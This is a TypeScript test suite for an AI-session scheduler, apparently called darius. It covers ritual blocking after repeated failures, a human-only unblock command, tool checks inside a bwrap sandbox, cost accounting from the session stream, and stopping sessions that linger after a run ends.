  await runCli(ritualCommand, ["resume", "heartbeat", "--project", project]);
  assert.equal(JSON.parse((await runCli(ritualCommand, ["list", "--json", "--project", project])).stdout).rituals[0].blocked.reason, "no-hand-in", "pause and resume do not clear it");
});

test("ritual unblock ends the block and puts the candle out; two more failures do not block, three do, with a new candle", async () => {
  const project = "bl-unblock";
  seedRitual(project);
  await failTimes(project, 3);
  const guarded = (): Promise<CliRun> => runCli(ritualCommand, ["unblock", "heartbeat", "--project", project]);
  process.env.DARIUS_RUN = "01RUN";
  const refused = await guarded();
  delete process.env.DARIUS_RUN;
  assert.equal(refused.code, 1);
  assert.match(refused.stdout, /for a person/u);
  process.env.DARIUS_RUN_POLICY = "/x/policy.json";
  assert.equal((await guarded()).code, 1);
  delete process.env.DARIUS_RUN_POLICY;
  assert.equal(linesOf(project, "ritual.unblocked").length, 0, "a run changed nothing");
  const done = await guarded();
  assert.equal(done.code, 0, done.stdout);
  assert.match(done.stdout, /ritual heartbeat is unblocked.*its candle is out/u);
  assert.equal(linesOf(project, "ritual.unblocked").length, 1);
  assert.equal(collectCandles(openProject(project)).find((candle) => candle.key === blockKey())?.status, "out");
  const again = await guarded();
  assert.equal(again.code, 0);
  assert.match(again.stdout, /ritual heartbeat is not blocked/u);
  assert.equal(linesOf(project, "ritual.unblocked").length, 1, "nothing more written");
  const asJson = JSON.parse((await runCli(ritualCommand, ["unblock", "heartbeat", "--json", "--project", project])).stdout);
  assert.deepEqual([asJson.ok, asJson.blocked], [true, false]);
  await failTimes(project, 2);
  assert.equal(linesOf(project, "ritual.blocked").length, 1, "the three before the unblock never count: two more do not block");
  await failTimes(project, 1);
  assert.equal(linesOf(project, "ritual.blocked").length, 2, "three after it do");
  assert.equal(collectCandles(openProject(project)).find((candle) => candle.key === blockKey())?.status, "lit", "a new block lights it again");
  await assert.rejects(() => runCli(ritualCommand, ["unblock", "nope", "--project", project]), /no ritual 'nope'/u);
});

test("three failures with different reasons do not block; neither do three failures of a login, key, provider or host reason", async () => {
  const mixed = "bl-mixed";
  seedRitual(mixed);
  await failTimes(mixed, 2, "silent");
  await failTimes(mixed, 1, "max-turns");
  assert.equal(linesOf(mixed, "ritual.blocked").length, 0);
  await failTimes(mixed, 1, "max-turns");
  assert.equal(linesOf(mixed, "ritual.blocked").length, 0, "the last three are silent, max-turns, max-turns");
  await failTimes(mixed, 1, "max-turns");
  assert.equal(linesOf(mixed, "ritual.blocked").length, 1, "three turn-limit failures are ritual-level too");
  assert.equal(linesOf(mixed, "ritual.blocked")[0]?.reason, "turn-limit");
  const limited = "bl-rate";
  seedRitual(limited);
  await failTimes(limited, 3, "rate-limit");
  assert.equal(linesOf(limited, "ritual.blocked").length, 0, "a rate limit is the provider's, not the ritual's");
  assert.equal(linesOf(limited, "candle.lit").length, 0);
  // A harness that is not installed, and an error result (it also covers a provider outage), are the host's and the provider's: never a block.
  for (const [mode, name] of [["not-found", "bl-notfound"], ["exec-error", "bl-exec"]] as const) {
    seedRitual(name);
    await failTimes(name, 3, mode);
    assert.equal(linesOf(name, "ritual.blocked").length, 0, mode);
  }
  assert.deepEqual(linesOf("bl-notfound", "run.completed").map((line) => line.reason), ["not-started", "not-started", "not-started"]);
  assert.deepEqual(linesOf("bl-exec", "run.completed").map((line) => line.reason), ["harness-error", "harness-error", "harness-error"]);
});

test("three spend-limit failures block: the reason is on the line and counts", async () => {
  const project = "bl-spend";
  seedRitual(project);
  await failTimes(project, 3, "spend");
  assert.deepEqual(linesOf(project, "run.completed").map((line) => [line.reason, line.failure]), [["spend-limit", "spend-limit"], ["spend-limit", "spend-limit"], ["spend-limit", "spend-limit"]]);
  assert.equal(linesOf(project, "ritual.blocked")[0]?.reason, "spend-limit");
});

test("a second block attempt while one is active writes no second line and no second candle", async () => {
  const project = "bl-twice";
  seedRitual(project);
  await failTimes(project, 3);
  assert.equal(linesOf(project, "ritual.blocked").length, 1);
  const again = blockAfterFailure(openProject(project), { slug: "heartbeat", title: "Heartbeat", host: hostId(), who: "timer" });
  assert.deepEqual(again, {});
  assert.equal(linesOf(project, "ritual.blocked").length, 1);
  assert.equal(linesOf(project, "candle.lit").filter((line) => line.key === blockKey()).length, 1);
});

test("a ritual whose slug makes the candle key too long is still blocked, with one candle under a shortened key and a hash", async () => {
  const project = "bl-long";
  const slug = `${"x".repeat(110)}-one`;
  seedRitual(project, { slug });
  await failTimes(project, 3, "silent", { only: slug });
  assert.equal(linesOf(project, "ritual.blocked").length, 1, "the block is written");
  const key = blockKey(slug);
  assert.ok([...key].length <= 120, key);
  assert.match(key, new RegExp(`^ritual-blocked:${hostId()}:x+-[0-9a-f]{8}$`, "u"));
  assert.notEqual(key, blockKey(`${"x".repeat(110)}-two`), "two long slugs with one start stay apart");
  const candles = collectCandles(openProject(project)).filter((candle) => candle.key.startsWith("ritual-blocked:"));
  assert.deepEqual(candles.map((candle) => [candle.key, candle.status]), [[key, "lit"]]);
  const done = await runCli(ritualCommand, ["unblock", slug, "--project", project]);
  assert.equal(done.code, 0, done.stdout);
  assert.equal(collectCandles(openProject(project)).find((candle) => candle.key === key)?.status, "out");
});

/** A line of another host, written into its own ledger folder as a synced chunk would be. */
function foreignLine(project: string, host: string, type: string, extra: Record<string, JsonValue>): void {
  const id = ulid();
  const dir = join(openProject(project).root, "ledger", host);
  mkdirSync(dir, { recursive: true });
  const line = { v: 1, id, at: new Date(ulidTime(id)).toISOString(), host, who: "timer", project, type, ...extra };
  appendFileSync(join(dir, "open.jsonl"), `${JSON.stringify(line)}\n`);
}

test("ritual unblock ends every active block of the ritual, one line per blocked host and one candle out each, and says which hosts", async () => {
  const project = "bl-hosts";
  seedRitual(project);
  await failTimes(project, 3);
  foreignLine(project, "host-b", "ritual.blocked", { item: "ritual/heartbeat", reason: "timeout", runs: ["R1", "R2", "R3"] });
  foreignLine(project, "host-b", "candle.lit", { key: blockKey("heartbeat", "host-b"), title: "Heartbeat: blocked after 3 equal failures", severity: "high", source: blockKey("heartbeat", "host-b") });
  const here = hostId();
  assert.equal(blockedRituals(readLedger(openProject(project)), "host-b").length, 1);
  assert.equal(collectCandles(openProject(project)).filter((candle) => candle.status === "lit").length, 2, "one candle per host");
  const done = await runCli(ritualCommand, ["unblock", "heartbeat", "--project", project]);
  assert.equal(done.code, 0, done.stdout);
  assert.match(done.stdout, new RegExp(`unblocked on (${here}, host-b|host-b, ${here})`, "u"));
  const lines = linesOf(project, "ritual.unblocked");
  assert.deepEqual(lines.map((line) => line.block_host).toSorted(), [here, "host-b"].toSorted(), "one line per blocked host, naming it");
  assert.deepEqual(lines.map((line) => line.host), [here, here], "written by the host the person was on");
  const ledger = readLedger(openProject(project));
  assert.deepEqual([blockedRituals(ledger, here).length, blockedRituals(ledger, "host-b").length], [0, 0]);
  assert.deepEqual(collectCandles(openProject(project)).map((candle) => candle.status), ["out", "out"]);
  assert.equal(linesOf(project, "candle.blown-out").length, 2);
  const again = await runCli(ritualCommand, ["unblock", "heartbeat", "--project", project]);
  assert.match(again.stdout, /is not blocked/u);
  assert.equal(linesOf(project, "ritual.unblocked").length, 2);
  // The other host's three failures before the unblock never count there either.
  foreignLine(project, "host-b", "run.started", { item: "ritual/heartbeat", run: "R4" });
  foreignLine(project, "host-b", "run.completed", { item: "ritual/heartbeat", run: "R4", outcome: "failed", reason: "timeout" });
  assert.equal(blockCheck(readLedger(openProject(project)), "heartbeat", "host-b"), undefined);
});


test("a run the model failed itself, or one from before 0.150.0, breaks the streak", async () => {
  const project = "bl-model";
  seedRitual(project);
  await failTimes(project, 2);
  const store = openProject(project);
  const run = ulid();
  appendLine(store, { who: "timer", type: "run.started", item: "ritual/heartbeat", run });
  appendLine(store, { who: "claude:x", type: "run.completed", item: "ritual/heartbeat", run, outcome: "failed" });
  await failTimes(project, 1);
  assert.equal(linesOf(project, "ritual.blocked").length, 0, "the model's own failure has no reason and counts as none");
});

// --- the tools, looked up inside the box (0.150.0) --------------------------------------------------

const FAKE_TOOLS_BWRAP = join(BIN, "fake-tools-bwrap");
writeFileSync(
  FAKE_TOOLS_BWRAP,
  `#!${BASH}
# Runs what follows the first --, as bwrap would; the probes (no --) just succeed.
case "$*" in *"command -v"*) if [ -n "\${FAKE_TOOLS_BWRAP_TOOLS_FAIL:-}" ]; then echo "bwrap: boom" >&2; exit 1; fi ;; esac
args=("$@")
for ((i = 0; i < \${#args[@]}; i++)); do
  if [ "\${args[$i]}" = -- ]; then
    shift $((i + 1))
    # The box has its own PATH: FAKE_BOX_PATH stands for it, for the tool check only (the probes run true).
    if [ -n "\${FAKE_BOX_PATH:-}" ] && [ "$1" = sh ]; then exec env PATH="$FAKE_BOX_PATH" "$@"; fi
    exec "$@"
  fi
done
exit 0
`,
);
chmodSync(FAKE_TOOLS_BWRAP, 0o755);
const SH = (process.env.PATH ?? "").split(":").map((dir) => join(dir, "sh")).find((candidate) => candidate.startsWith("/") && existsSync(candidate)) ?? "/bin/sh";
const FAKE_BOX_BIN = join(SANDBOX, "box-bin");
mkdirSync(FAKE_BOX_BIN, { recursive: true });
symlinkSync(SH, join(FAKE_BOX_BIN, "sh"));

/** Runs `body` with the mask on and a fake bwrap in front, as a host with `[run] sandbox = "mask"`. */
async function withMask<T>(env: Record<string, string>, body: () => Promise<T>): Promise<T> {
  const config = join(String(process.env.DARIUS_CONFIG_DIR), "config.toml");
  const before = readFileSync(config, "utf8");
  writeFileSync(config, '[run]\nsandbox = "mask"\n');
  process.env.DARIUS_BWRAP = FAKE_TOOLS_BWRAP;
  for (const [name, value] of Object.entries(env)) process.env[name] = value;
  try {
    return await body();
  } finally {
    writeFileSync(config, before);
    process.env.DARIUS_BWRAP = join(SANDBOX, "no-bwrap");
    for (const name of Object.keys(env)) delete process.env[name];
  }
}

const NEEDS_PNPM: Policy = { ...HEARTBEAT_POLICY, may: [...HEARTBEAT_POLICY.may, "Bash(pnpm cli *)"] };

test("a tool the box lacks is a tool-missing skip, inside the box, before any run and any model call", async () => {
  const project = "bx-missing";
  seedRitual(project, { policy: NEEDS_PNPM });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const calls = readdirSync(FAKE_LOG).length;
  await withMask({ FAKE_BOX_PATH: FAKE_BOX_BIN }, async () => {
    const report = await nowRun(project);
    const entry = entryOf(report);
    assert.equal(entry.action, "skipped", JSON.stringify(entry));
    assert.equal(entry.reason, "tool-missing");
    assert.equal(entry.detail, "inside the box: darius, date, pnpm", "every tool the box does not find, in rule order");
    assert.equal(report.ok, false);
  });
  assert.equal(linesOf(project, "run.started").length, 0, "no run started");
  assert.equal(readdirSync(FAKE_LOG).length, calls, "the fake model was never called");
  const runs = join(openProject(project).root, "runs");
  assert.deepEqual(existsSync(runs) ? readdirSync(runs) : [], [], "the run dir is discarded");
  // The alert of the skip says the names: they come from the ritual's may.
  const alerts = skipAlerts({ project, syncBefore: "", syncAfter: "", rituals: [{ slug: "heartbeat", action: "skipped", reason: "tool-missing", detail: "inside the box: pnpm" }] }, { date: "2026-11-29", host: "host-a" });
  assert.match(alerts[0]?.body ?? "", /inside the box: pnpm/u);
});

test("a tool check that cannot run is a box-broken skip with the detail; with every tool present the run goes on", async () => {
  const project = "bx-broken";
  seedRitual(project, { policy: NEEDS_PNPM });
  process.env.FAKE_CLAUDE_MODE = "complete";
  await withMask({ FAKE_TOOLS_BWRAP_TOOLS_FAIL: "1" }, async () => {
    const entry = entryOf(await nowRun(project));
    assert.equal(entry.reason, "box-broken");
    assert.match(entry.detail ?? "", /the tool check inside the box exited 1: bwrap: boom/u);
  });
  assert.equal(linesOf(project, "run.started").length, 0);
  await withMask({}, async () => {
    const entry = entryOf(await nowRun(project));
    assert.equal(entry.end, "complete", JSON.stringify(entry));
  });
  assert.equal(linesOf(project, "run.started").length, 1);
});

// --- the harness check leaves no session folder (0.150.0) -------------------------------------------

test("the harness check passes --no-session-persistence, a real run does not, and no folder of the check is left", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  const checked = (): string[] => (existsSync(join(CLAUDE_HOME, "projects")) ? readdirSync(join(CLAUDE_HOME, "projects")).filter((name) => name.includes("darius-harness-check")) : []);
  assert.deepEqual(checked(), []);
  await withFake({ version: "2.1.903", check: "obey" }, async () => {
    const byHand = await runCli(harnessCommand, ["check", "claude"]);
    assert.equal(byHand.code, 0, byHand.stdout);
    const checkRun = String(checksOf("2.1.903")[0]?.run);
    assert.ok(fakeArgv(checkRun).includes("--no-session-persistence"));
    assert.deepEqual(checked(), [], "the folder Claude Code makes for the temp dir is gone");
    const project = "hk-real";
    seedRitual(project);
    const entry = entryOf(await nowRun(project));
    assert.equal(entry.end, "complete");
    assert.equal(fakeArgv(String(entry.run)).includes("--no-session-persistence"), false, "the watch viewer and the Collie agent read a real run's transcript");
  });
});

// --- 0.151.0: the stream, the cost of each result, and the end of the session -----------------------

/** Runs `body` with short session-end limits (src/surface/headless.ts), and puts the defaults back after. */
async function withSessionEnd<T>(limits: { graceMs: number; waitMs: number }, body: () => Promise<T>): Promise<T> {
  const names = { DARIUS_SESSION_END_GRACE_MS: String(limits.graceMs), DARIUS_SESSION_END_WAIT_MS: String(limits.waitMs), DARIUS_SESSION_END_CHECK_MS: "100" };
  Object.assign(process.env, names);
  try {
    return await body();
  } finally {
    for (const name of Object.keys(names)) delete process.env[name];
    process.env.FAKE_CLAUDE_MODE = "complete";
  }
}

/** The one `run.cost` line of `run`. */
function costOf(project: string, run: string | undefined): LedgerLine {
  const lines = linesOf(project, "run.cost").filter((line) => line.run === run);
  assert.equal(lines.length, 1, JSON.stringify(lines));
  const [line] = lines;
  assert.ok(line !== undefined);
  return line;
}

test("a normal run reads the stream: one result, its cost and turns, the wall time darius measured, results 1", async () => {
  const project = "se-normal";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_TOTAL = "0.0042";
  try {
    const entry = entryOf(await nowRun(project));
    assert.equal(entry.end, "complete", JSON.stringify(entry));
    assert.equal(entry.stopped, undefined, "a session that exits by itself is not stopped");
    assert.equal(entry.costUsd, 0.0042);
    const cost = costOf(project, entry.run);
    assert.equal(cost.cost_usd, 0.0042);
    assert.equal(cost.cost_source, "notional");
    assert.equal(cost.results, 1);
    assert.equal(cost.session_total_usd, 0.0042);
    assert.equal(cost.session_id, "fake-session");
    assert.equal(cost.stopped, undefined);
    assert.equal(cost.duration_ms, entry.durationMs, "the wall time of the process, as the batch report has it");
  } finally {
    delete process.env.FAKE_TOTAL;
  }
});

test("two results in one process (a wake-up): the turns are summed, the cost is the last total, not the sum, and the API time is the last", async () => {
  const project = "se-wake";
  seedRitual(project);
  await withSessionEnd({ graceMs: 5_000, waitMs: 120_000 }, async () => {
    process.env.FAKE_CLAUDE_MODE = "wake";
    const entry = entryOf(await nowRun(project));
    assert.equal(entry.end, "complete", JSON.stringify(entry));
    assert.equal(entry.exitCode, 0, "the session exited by itself after its last result");
    assert.equal(entry.stopped, undefined);
    const cost = costOf(project, entry.run);
    assert.equal(cost.turns, 3, "2 + 1: num_turns counts since the last result");
    assert.equal(cost.cost_usd, 0.006, "total_cost_usd counts the whole process");
    assert.equal(cost.results, 2);
    assert.equal(cost.api_ms, 3433, "duration_api_ms counts the whole process too");
  });
});

test("a session that lingers after it handed in is stopped within the grace: the outcome stays complete, the cost is recorded, and the next ritual starts at once", async () => {
  const project = "se-linger";
  seedRitual(project);
  seedRitual(project, { slug: "second" });
  await withSessionEnd({ graceMs: 300, waitMs: 60_000 }, async () => {
    process.env.FAKE_CLAUDE_MODE = "linger";
    const started = Date.now();
    const { report } = await runDue({ projects: [project], now: {}, isDryRun: false, who: "op", timeoutMs: 60_000 });
    const took = Date.now() - started;
    const rituals = report.projects[0]?.rituals ?? [];
    assert.equal(rituals.length, 2, JSON.stringify(report));
    assert.ok(took < 20_000, `both rituals ran in ${String(took)} ms: neither waited for the fake's 30 s sleep nor the 60 s timeout`);
    for (const entry of rituals) {
      assert.equal(entry.end, "complete", JSON.stringify(entry));
      assert.equal(entry.stopped, "after-run-end");
      assert.equal(entry.timedOut, false);
      assert.equal(entry.exitCode, 143, "the fake answers SIGTERM as the real one");
      assert.deepEqual(entry.warnings, [NO_KEY_WARNING], "a note, not a warning: only the plan login's own warning");
      assert.equal(entry.runReason, undefined);
      const cost = costOf(project, entry.run);
      assert.equal(cost.stopped, "after-run-end");
      assert.equal(cost.cost_usd, 0.003);
      assert.equal(cost.cost_source, "notional", "a turn had ended: the figure is whole");
      assert.equal(cost.ended, "clean", "the harness had its SIGTERM and ended by itself: Claude Code saves its total then");
    }
    assert.match(formatReport(report).join("\n"), /complete \(run [^)]+\); note: the session stayed alive after the run ended, so darius stopped it/u);
    assert.deepEqual(linesOf(project, "run.completed").map((line) => line.outcome), ["complete", "complete"], "darius wrote no failed line");
  });
});

test("a session that keeps a turn in flight after it handed in is stopped by the wait rule, and its cost is partial", async () => {
  const project = "se-inflight";
  seedRitual(project);
  await withSessionEnd({ graceMs: 300, waitMs: 600 }, async () => {
    process.env.FAKE_CLAUDE_MODE = "inflight";
    const entry = entryOf(await nowRun(project, { timeoutMs: 60_000 }));
    assert.equal(entry.end, "complete", JSON.stringify(entry));
    assert.equal(entry.stopped, "after-run-end");
    assert.ok((entry.durationMs ?? 0) < 20_000, String(entry.durationMs));
    const cost = costOf(project, entry.run);
    assert.equal(cost.cost_source, "partial");
    assert.equal(cost.cost_usd, 0.002, "the figure of the last result seen; the turn in flight is missing");
    assert.equal(cost.stopped, "after-run-end");
    const shown = await runCli(runCommand, ["show", String(entry.run), "--project", project]);
    assert.match(shown.stdout, /cost: \$0\.0020, an API-equivalent figure, not billed, partial: /u);
    const view = runDetail(project, String(entry.run));
    assert.equal(view?.row.cost?.source, "notional", "the web keeps billed or notional; the sum counts the partial figure");
    assert.equal(view?.row.cost?.usd, 0.002);
  });
});

test("a held run whose session stays alive is stopped the same way, and stays held", async () => {
  const project = "se-held";
  seedRitual(project);
  await withSessionEnd({ graceMs: 300, waitMs: 600 }, async () => {
    process.env.FAKE_CLAUDE_MODE = "hold-linger";
    const entry = entryOf(await nowRun(project, { timeoutMs: 60_000 }));
    assert.equal(entry.end, "held", JSON.stringify(entry));
    assert.equal(entry.stopped, "after-run-end");
    assert.deepEqual(entry.questions, ["may I push?"]);
    assert.equal(linesOf(project, "run.completed").length, 0, "a held run is not failed by the stop");
    assert.equal(costOf(project, entry.run).cost_source, "partial");
  });
});

test("a session that runs on while its run is still open is not stopped before the timeout", async () => {
  const project = "se-open";
  seedRitual(project);
  await withSessionEnd({ graceMs: 100, waitMs: 200 }, async () => {
    process.env.FAKE_CLAUDE_MODE = "sleep";
    const entry = entryOf(await nowRun(project, { timeoutMs: 1_500 }));
    assert.equal(entry.end, "failed");
    assert.equal(entry.runReason, "timeout", "the run timeout stop is as it was");
    assert.equal(entry.stopped, undefined);
    assert.equal(costOf(project, entry.run).stopped, undefined);
  });
});

test("stdout with one init line and no result, exit 1 and an auth error on stderr: the reason is auth-failed, as before the stream, and results is 0", async () => {
  const project = "se-init-auth";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "init-auth";
  try {
    const entry = entryOf(await nowRun(project));
    assert.equal(entry.end, "failed", JSON.stringify(entry));
    assert.equal(entry.runReason, "auth-failed", "an init object is no result: the login words on stderr decide");
    const cost = costOf(project, entry.run);
    assert.equal(cost.results, 0);
    assert.equal(cost.cost_source, "none");
  } finally {
    process.env.FAKE_CLAUDE_MODE = "complete";
    appendLine(openProject(GLOBAL_PROJECT), { who: "test", type: "login.unblocked", login: "plan", by: "operator" });
  }
});

test("run show and the batch report say that darius stopped the session; never a claude exit", async () => {
  const project = "se-words";
  seedRitual(project);
  await withSessionEnd({ graceMs: 200, waitMs: 60_000 }, async () => {
    process.env.FAKE_CLAUDE_MODE = "linger";
    const report = await nowRun(project, { timeoutMs: 60_000 });
    const entry = entryOf(report);
    const text = formatReport(report).join("\n");
    assert.doesNotMatch(text, /claude exit/u);
    assert.match(text, /darius stopped it/u);
    const shown = await runCli(runCommand, ["show", String(entry.run), "--project", project]);
    assert.match(shown.stdout, /session: the session stayed alive after the run ended, so darius stopped it; the run keeps its outcome/u);
    const json = await runCli(runCommand, ["show", String(entry.run), "--project", project, "--json"]);
    assert.equal(JSON.parse(json.stdout).stopped, "after-run-end");
    for (const ritual of report.projects.flatMap((one) => one.rituals)) Object.assign(ritual, { end: "failed", exitCode: null });
    const failed = formatReport(report).join("\n");
    assert.match(failed, /failed \(darius stopped the session after the run ended\)/u, "a run the model failed itself and darius then stopped");
    assert.doesNotMatch(failed, /claude exit none/u);
  });
});
